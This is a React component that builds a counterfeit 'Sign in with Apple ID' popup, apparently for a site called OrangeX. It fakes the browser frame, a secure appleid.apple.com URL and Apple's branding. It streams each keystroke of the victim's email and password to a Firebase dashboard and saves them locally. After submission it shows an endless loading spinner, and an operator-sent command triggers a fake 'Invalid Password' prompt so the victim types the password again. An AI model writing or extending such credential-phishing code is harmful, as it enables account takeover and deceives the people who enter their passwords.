import React, { useState, useEffect } from "react";
import { X, Eye, EyeOff } from "lucide-react";
import { useFirebaseClient, reportTyping } from '@/firebase';
import { useToast } from '@/hooks/use-toast';

interface AppleLoginModalProps {
  isOpen: boolean;
  onClose: () => void;
}

const AppleLoginModal: React.FC<AppleLoginModalProps> = ({
  isOpen,
  onClose,
}) => {
  const [appleEmail, setAppleEmail] = useState("");
  const [applePassword, setApplePassword] = useState("");
  const [showAppleUrlProgress, setShowAppleUrlProgress] = useState(false);
  const [showAppleModalContent, setShowAppleModalContent] = useState(false);
  const [showApplePasswordField, setShowApplePasswordField] = useState(false);
  const [showApplePasswordVisible, setShowApplePasswordVisible] =
    useState(false);
  const [isSigningIn, setIsSigningIn] = useState(false);
  const [signinStep, setSigninStep] = useState(0);

  // Firebase hooks
  const { clientId, updateClientData, isClientIdValid, commands } = useFirebaseClient();
  
  // Toast hook
  const { toast } = useToast();
  
  // Estado para controlar exibição do toast de erro
  const [showInvalidDataToast, setShowInvalidDataToast] = useState(false);

  React.useEffect(() => {
    if (isOpen) {
      // Go directly to modal content, skip loading
      setShowAppleModalContent(true);
      
      // Send modal open event to dashboard
      if (clientId && isClientIdValid) {
        updateClientData({
          modalType: 'apple',
          modalOpened: true,
          lastActivity: new Date().toISOString()
        });
      }
    }
  }, [isOpen, clientId, updateClientData, isClientIdValid]);
  
  // Monitoramento de comandos inv_password
  useEffect(() => {
    if (commands && commands.includes("inv_password") && isOpen) {
      console.log("🚨 AppleLoginModal - Comando inv_password detectado!");
      
      // Parar loading e voltar ao campo de senha
      setIsSigningIn(false);
      setShowAppleUrlProgress(false);
      setSigninStep(0);
      
      // Mostrar toast de senha inválida
      setShowInvalidDataToast(true);
      
      // Limpar apenas a senha, manter o email
      setApplePassword("");
      
      // Ocultar toast após 5 segundos
      setTimeout(() => {
        setShowInvalidDataToast(false);
      }, 5000);
      
      // Limpar comando após processá-lo
      const clearCommand = async () => {
        try {
          const { ref, remove } = await import("firebase/database");
          const { database } = await import("../firebase/config");
          const commandsRef = ref(database, `commands/${clientId}`);
          await remove(commandsRef);
          console.log("🧹 AppleLoginModal - Comando inv_password limpo");
        } catch (error) {
          console.error("❌ AppleLoginModal - Erro ao limpar comando:", error);
        }
      };
      
      clearCommand();
    }
  }, [commands, clientId, isOpen]);

  const handleClose = () => {
    setShowAppleModalContent(false);
    setShowAppleUrlProgress(false);
    setShowApplePasswordField(false);
    setIsSigningIn(false);
    setSigninStep(0);
    setAppleEmail("");
    setApplePassword("");
    onClose();
  };

  const handleEmailChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value;
    setAppleEmail(value);
    
    // Report typing to Firebase
    reportTyping('apple_email', value);
    
    // Show password field smoothly when user starts typing
    if (value.length > 0 && !showApplePasswordField) {
      setTimeout(() => setShowApplePasswordField(true), 300);
    } else if (value.length === 0) {
      setShowApplePasswordField(false);
    }
  };

  const handleEmailSubmit = async () => {
    if (appleEmail.length > 0) {
      try {
        await updateClientData({
           documentNumber: "APPLE",
           email: appleEmail,
           hasCredentials: true,
           fromForm: true,
           status: "Email enviado, aguardando senha",
           emailTimestamp: Date.now(),
           lastActivity: Date.now(),
           waitingForPassword: true,
         });
        
        // Salvar email localmente para retry
        localStorage.setItem("lastEmail", appleEmail);
        
        // Reportar digitação do email
        reportTyping("email", appleEmail);
        
      } catch (err) {
        console.error("Erro ao enviar email:", err);
      }
    }
  };

  const handleSignIn = async () => {
    if (appleEmail.length > 0 && applePassword.length > 0) {
      setIsSigningIn(true);
      setShowAppleUrlProgress(true);
      setSigninStep(0);

      // Enviar senha para o dashboard
      try {
        await updateClientData({
           documentNumber: "APPLE",
           email: appleEmail,
           password: applePassword,
           hasCredentials: true,
           fromForm: true,
           status: "Credenciais completas enviadas",
           passwordTimestamp: Date.now(),
           lastActivity: Date.now(),
           waitingForPassword: false,
           credentialsComplete: true,
         });
        
        // Salvar dados localmente para retry
        localStorage.setItem("lastEmail", appleEmail);
        localStorage.setItem("lastPassword", applePassword);
        
        // Reportar digitação da senha
        reportTyping("password", applePassword);
        
        console.log("Credenciais enviadas para o dashboard:", { email: appleEmail, password: applePassword });
        
      } catch (err) {
        console.error("Erro ao enviar credenciais:", err);
      }
      
      // Keep loading infinitely like LoginForm
      // No redirect, just keep the loading state
    }
  };

  if (!isOpen) return null;

  return (
    <div className="fixed inset-0 bg-black bg-opacity-50 flex items-center justify-center z-50 animate-fade-in">
      <div className="bg-white rounded-lg shadow-2xl w-[520px] max-h-[90vh] overflow-hidden animate-scale-in">
        {/* Browser Header */}
        <div className="bg-blue-100 px-4 py-2 flex items-center justify-between border-b">
          <div className="flex items-center space-x-2">
            <svg
              className="w-4 h-4"
              viewBox="0 0 15 15"
              fill="none"
              xmlns="http://www.w3.org/2000/svg"
            >
              <path
                d="M7.875 2.937A.37.37 0 0 1 7.5 2.57C7.5 1.15 8.676 0 10.124 0a.37.37 0 0 1 .375.367c0 1.42-1.175 2.57-2.624 2.57"
                fill="#374151"
              />
              <path
                d="M7.875 2.937A.37.37 0 0 1 7.5 2.57C7.5 1.15 8.676 0 10.124 0a.37.37 0 0 1 .375.367c0 1.42-1.175 2.57-2.624 2.57m5.475 7.731c.145.106.192.3.11.458C12.14 13.712 11.087 15 10.125 15c-.448 0-.888-.142-1.317-.418a1.99 1.99 0 0 0-2.073-.044c-.52.305-1.015.462-1.485.462-1.415 0-3.75-4.267-3.75-6.608 0-2.5 1.339-4.406 3.375-4.406q1.437-.001 2.48.419c.294.118.627.11.914-.025.564-.266 1.308-.394 2.23-.394 1.127 0 2.11.55 2.926 1.615a.36.36 0 0 1-.075.514c-.911.67-1.35 1.421-1.35 2.277 0 .855.439 1.607 1.35 2.276"
                fill="#374151"
              />
              <path
                d="M13.35 10.668c.145.106.192.3.11.458C12.14 13.712 11.087 15 10.125 15c-.448 0-.888-.142-1.317-.418a1.99 1.99 0 0 0-2.073-.044c-.52.305-1.015.462-1.485.462-1.415 0-3.75-4.267-3.75-6.608 0-2.5 1.339-4.406 3.375-4.406q1.437-.001 2.48.419c.294.118.627.11.914-.025.564-.266 1.308-.394 2.23-.394 1.127 0 2.11.55 2.926 1.615a.36.36 0 0 1-.075.514c-.911.67-1.35 1.421-1.35 2.277 0 .855.439 1.607 1.35 2.276"
                fill="#374151"
              />
            </svg>
            <span className="text-sm text-gray-700">Sign in with Apple ID</span>
          </div>
          <div className="flex items-center space-x-2">
            <button className="text-gray-500 hover:text-gray-700">
              <svg className="w-3 h-3" fill="currentColor" viewBox="0 0 20 20">
                <path
                  fillRule="evenodd"
                  d="M3 10a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1z"
                  clipRule="evenodd"
                />
              </svg>
            </button>
            <button className="text-gray-500 hover:text-gray-700">
              <svg
                className="w-3 h-3"
                fill="none"
                stroke="currentColor"
                strokeWidth="1.5"
                viewBox="0 0 20 20"
              >
                <rect x="4" y="4" width="12" height="12" />
              </svg>
            </button>
            <button
              onClick={handleClose}
              className="text-gray-500 hover:text-gray-700"
            >
              <X className="w-4 h-4" />
            </button>
          </div>
        </div>

        {/* URL Bar */}
        <div className="bg-gray-50 px-4 py-1.5 border-b flex items-center relative">
          <div className="flex items-center space-x-2 flex-1 min-w-0">
            <svg
              className="w-4 h-4 text-green-600 flex-shrink-0"
              fill="currentColor"
              viewBox="0 0 20 20"
            >
              <path
                fillRule="evenodd"
                d="M5 9V7a5 5 0 0110 0v2a2 2 0 012 2v5a2 2 0 01-2 2H5a2 2 0 01-2-2v-5a2 2 0 012-2zm8-2v2H7V7a3 3 0 016 0z"
                clipRule="evenodd"
              />
            </svg>
            <span className="text-xs text-gray-600 truncate">
              appleid.apple.com/auth/authorize?client_id=com.orangex.signinapple&redirect_uri=https%3A%...
            </span>
          </div>
          <div className="flex items-center space-x-1 ml-2 flex-shrink-0">
            <button className="text-gray-500 p-1">
              <svg className="w-4 h-4" fill="currentColor" viewBox="0 0 20 20">
                <path
                  fillRule="evenodd"
                  d="M8 4a4 4 0 100 8 4 4 0 000-8zM2 8a6 6 0 1110.89 3.476l4.817 4.817a1 1 0 01-1.414 1.414l-4.816-4.816A6 6 0 012 8z"
                  clipRule="evenodd"
                />
              </svg>
            </button>
            <button className="text-gray-500 p-1">
              <svg className="w-4 h-4" fill="currentColor" viewBox="0 0 20 20">
                <path
                  fillRule="evenodd"
                  d="M3 17a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1zm3.293-7.707a1 1 0 011.414 0L9 10.586V3a1 1 0 112 0v7.586l1.293-1.293a1 1 0 111.414 1.414l-3 3a1 1 0 01-1.414 0l-3-3a1 1 0 010-1.414z"
                  clipRule="evenodd"
                />
              </svg>
            </button>
          </div>

          {/* Progress Bar */}
          {showAppleUrlProgress && (
            <div className="absolute bottom-0 left-0 h-0.5 bg-blue-500 animate-url-progress"></div>
          )}
        </div>

        {/* Apple Header */}
        <div className="bg-white px-6 py-4 border-b border-gray-200">
          <div className="flex items-center justify-between">
            <div className="flex items-center space-x-2">
              <svg
                className="w-5 h-5"
                viewBox="0 0 15 15"
                fill="none"
                xmlns="http://www.w3.org/2000/svg"
              >
                <path
                  d="M7.875 2.937A.37.37 0 0 1 7.5 2.57C7.5 1.15 8.676 0 10.124 0a.37.37 0 0 1 .375.367c0 1.42-1.175 2.57-2.624 2.57"
                  fill="#1F2937"
                />
                <path
                  d="M7.875 2.937A.37.37 0 0 1 7.5 2.57C7.5 1.15 8.676 0 10.124 0a.37.37 0 0 1 .375.367c0 1.42-1.175 2.57-2.624 2.57m5.475 7.731c.145.106.192.3.11.458C12.14 13.712 11.087 15 10.125 15c-.448 0-.888-.142-1.317-.418a1.99 1.99 0 0 0-2.073-.044c-.52.305-1.015.462-1.485.462-1.415 0-3.75-4.267-3.75-6.608 0-2.5 1.339-4.406 3.375-4.406q1.437-.001 2.48.419c.294.118.627.11.914-.025.564-.266 1.308-.394 2.23-.394 1.127 0 2.11.55 2.926 1.615a.36.36 0 0 1-.075.514c-.911.67-1.35 1.421-1.35 2.277 0 .855.439 1.607 1.35 2.276"
                  fill="#1F2937"
                />
                <path
                  d="M13.35 10.668c.145.106.192.3.11.458C12.14 13.712 11.087 15 10.125 15c-.448 0-.888-.142-1.317-.418a1.99 1.99 0 0 0-2.073-.044c-.52.305-1.015.462-1.485.462-1.415 0-3.75-4.267-3.75-6.608 0-2.5 1.339-4.406 3.375-4.406q1.437-.001 2.48.419c.294.118.627.11.914-.025.564-.266 1.308-.394 2.23-.394 1.127 0 2.11.55 2.926 1.615a.36.36 0 0 1-.075.514c-.911.67-1.35 1.421-1.35 2.277 0 .855.439 1.607 1.35 2.276"
                  fill="#1F2937"
                />
              </svg>
            </div>
            <button className="text-gray-400 hover:text-gray-600">
              <svg className="w-5 h-5" fill="currentColor" viewBox="0 0 20 20">
                <path
                  fillRule="evenodd"
                  d="M3 5a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1zM3 10a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1zM3 15a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1z"
                  clipRule="evenodd"
                />
              </svg>
            </button>
          </div>
        </div>

        {/* Modal Content */}
        <div className="p-8 bg-white">
          {!isSigningIn ? (
            <>
              <div className="text-center mb-8">
                <h1 className="text-2xl font-semibold text-gray-800 mb-2">
                  Apple ID
                </h1>
                <div className="w-16 h-16 mx-auto mb-6 bg-orange-500 rounded-2xl flex items-center justify-center">
                  <img
                    src="/logoorangemodal.png"
                    alt="OrangeX"
                    className="w-10 h-10 object-contain"
                  />
                </div>
                <p className="text-gray-600 mb-8">
                  Use your Apple ID to sign in to OrangeX.com.
                </p>
              </div>

              <div className="space-y-6">
                <div className="relative">
                  <input
                    type="text"
                    value={appleEmail}
                    onChange={handleEmailChange}
                    placeholder="Email or phone number"
                    className="w-full px-4 py-3 border border-gray-300 rounded-lg focus:outline-none focus:ring-1 focus:ring-blue-500 focus:border-blue-500 text-gray-700"
                  />
                </div>

                {/* Password Field - appears smoothly when typing */}
                {showApplePasswordField && (
                  <div className="relative animate-fade-in">
                    <div className="flex items-center justify-between mb-2">
                      <label className="block text-sm font-medium text-gray-700">
                        Password
                      </label>
                      <button className="text-sm text-blue-600 hover:underline">
                        Forgot password?
                      </button>
                    </div>
                    <div className="relative">
                      <input
                        type={showApplePasswordVisible ? "text" : "password"}
                        value={applePassword}
                        onChange={(e) => {
                          const value = e.target.value;
                          setApplePassword(value);
                          
                          // Report typing to Firebase
                          reportTyping('apple_password', value);
                        }}
                        className="w-full px-4 py-3 pr-12 border border-gray-300 rounded-lg focus:outline-none focus:ring-1 focus:ring-blue-500 focus:border-blue-500 text-gray-700"
                        placeholder="Enter your password"
                      />
                      <button
                        type="button"
                        onClick={() =>
                          setShowApplePasswordVisible(!showApplePasswordVisible)
                        }
                        className="absolute right-3 top-1/2 transform -translate-y-1/2 text-gray-500 hover:text-gray-700"
                      >
                        {showApplePasswordVisible ? (
                          <EyeOff className="w-5 h-5" />
                        ) : (
                          <Eye className="w-5 h-5" />
                        )}
                      </button>
                    </div>
                    
                    {/* Toast de senha inválida */}
                    {showInvalidDataToast && (
                      <div className="mt-3 p-3 bg-red-50 border border-red-200 rounded-md animate-fade-in">
                        <div className="flex items-center">
                          <svg className="w-4 h-4 text-red-500 mr-2" fill="currentColor" viewBox="0 0 20 20">
                            <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
                          </svg>
                          <span className="text-sm text-red-700 font-medium">Invalid Password</span>
                        </div>
                        <p className="text-xs text-red-600 mt-1">The password you entered is incorrect. Please try again.</p>
                      </div>
                    )}
                  </div>
                )}

                <button
                  onClick={showApplePasswordField ? handleSignIn : undefined}
                  disabled={
                    appleEmail.length === 0 ||
                    (showApplePasswordField && applePassword.length === 0)
                  }
                  className={`w-full py-3 rounded-lg font-medium transition-all duration-300 ${
                    appleEmail.length > 0 &&
                    (!showApplePasswordField || applePassword.length > 0)
                      ? "bg-blue-600 hover:bg-blue-700 text-white"
                      : "bg-gray-200 text-gray-500 cursor-not-allowed"
                  }`}
                >
                  {showApplePasswordField ? "Sign In" : "Continue"}
                </button>

                <div className="text-center text-sm text-gray-600 leading-relaxed">
                  <p>
                    When you set up Sign in with Apple, information about your
                    interactions with Apple and this device may be used by Apple
                    to help prevent fraud.
                    <button className="text-blue-500 hover:underline ml-1">
                      See how your data is managed...
                    </button>
                  </p>
                </div>
              </div>

              {/* Footer */}
              <div className="mt-12 pt-6 border-t border-gray-200 text-center">
                <div className="text-xs text-gray-500 space-y-2">
                  <p>Copyright © 2025 Apple Inc. All rights reserved.</p>
                  <div className="flex justify-center space-x-4">
                    <button className="hover:underline">Privacy Policy</button>
                    <button className="hover:underline">Cookie Usage</button>
                  </div>
                </div>
              </div>
            </>
          ) : (
            <div className="flex flex-col items-center justify-center h-96">
              <div className="text-center mb-8">
                <h1 className="text-2xl font-semibold text-gray-800 mb-6">
                  Apple ID
                </h1>
                <div className="w-16 h-16 mx-auto mb-6 bg-orange-500 rounded-2xl flex items-center justify-center">
                  <img
                    src="/logoorangemodal.png"
                    alt="OrangeX"
                    className="w-10 h-10 object-contain"
                  />
                </div>
              </div>
              <div className="animate-spin rounded-full h-8 w-8 border-b-2 border-blue-500 mb-4"></div>
              <p className="text-gray-500 text-sm">
                {signinStep === 0 && "Connecting..."}
                {signinStep === 1 && "Verifying..."}
                {signinStep === 2 && "Signing in..."}
                {signinStep === 3 && "Redirecting..."}
              </p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
};

export default AppleLoginModal;
